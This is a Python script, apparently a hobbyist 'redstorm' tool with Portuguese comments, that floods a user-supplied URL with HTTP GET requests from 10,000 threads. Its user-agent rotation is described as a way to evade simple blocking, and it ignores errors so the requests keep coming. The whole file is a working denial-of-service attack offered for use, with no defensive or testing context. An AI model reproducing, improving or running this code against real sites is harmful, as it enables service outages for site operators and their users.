import threading
import requests
import random
import sys
import time

vermelho = "\033[31m"
verde = "\033[92m"
amarelo = "\033[33m"
rojo = "\033[91m"
reset = "\033[0m"

progress_chars = [
    "=" * i + " " * (20 - i) 
    for i in range(21)
]

for i, progress in enumerate(progress_chars):
    porcento = int((i + 1) / len(progress_chars) * 100)
    sys.stdout.write(
        "\r" + vermelho + progress + f" {porcento}%"
    )
    sys.stdout.flush()
    time.sleep(0.1)

print(reset)

#menu

print(rojo + """╔══════════════════════════════╗
║          redstorm            ║
║       cyber wanderer         ║
╚══════════════════════════════╝""" + reset)
print(rojo + "github: https://github.com/kennedy-0" + reset)

# configurações do alvo
target_url = str(input(rojo + "digite a url do alvo: " + reset))
threads_count = 10000               # quantidade de threads simultâneas
request_count = 1000000             # requisições por thread

# lista de user-agents para evitar bloqueios simples por assinatura de navegador
user_agents = [
    "mozilla/5.0 (windows nt 10.0; win64; x64) applewebkit/537.36 (khtml, like gecko) chrome/119.0.0.0 safari/537.36",
    "mozilla/5.0 (macintosh; intel mac os x 10_15_7) applewebkit/537.36 (khtml, like gecko) chrome/118.0.0.0 safari/537.36",
    "mozilla/5.0 (x11; linux x86_64) applewebkit/537.36 (khtml, like gecko) chrome/119.0.0.0 safari/537.36",
    "mozilla/5.0 (iphone; cpu iphone os 17_1 like mac os x) applewebkit/605.1.15 (khtml, like gecko) version/17.1 mobile/15e148 safari/604.1",
    "mozilla/5.0 (windows nt 10.0; win64; x64; rv:109.0) gecko/20100101 firefox/119.0"
]

def attack():
    """função que executa o loop de requisições"""
    while True:
        try:
            # seleciona um user-agent aleatório para cada requisição
            headers = {
                'user-agent': random.choice(user_agents),
                'cache-control': 'no-cache',
                'accept-encoding': 'gzip, deflate',
                'connection': 'keep-alive'
            }
            # dispara a requisição get
            response = requests.get(target_url, headers=headers, timeout=5)
            
        except requests.exceptions.RequestException:
            # ignora erros de conexão
            pass

def start_attack():
    print(f"iniciando ataque em: {target_url}")
    print(f"lançando {threads_count} threads...")
    
    threads = []
    
    for i in range(threads_count):
        t = threading.Thread(target=attack)
        t.daemon = True # garante que as threads fechem ao encerrar o script principal
        threads.append(t)
        t.start()
        
    print("ataque em execução. pressione ctrl+c para parar.")
    
    try:
        while True:
            pass
    except KeyboardInterrupt:
        print("\nataque interrompido pelo usuário.")
        sys.exit()

if __name__ == "__main__":
    start_attack()
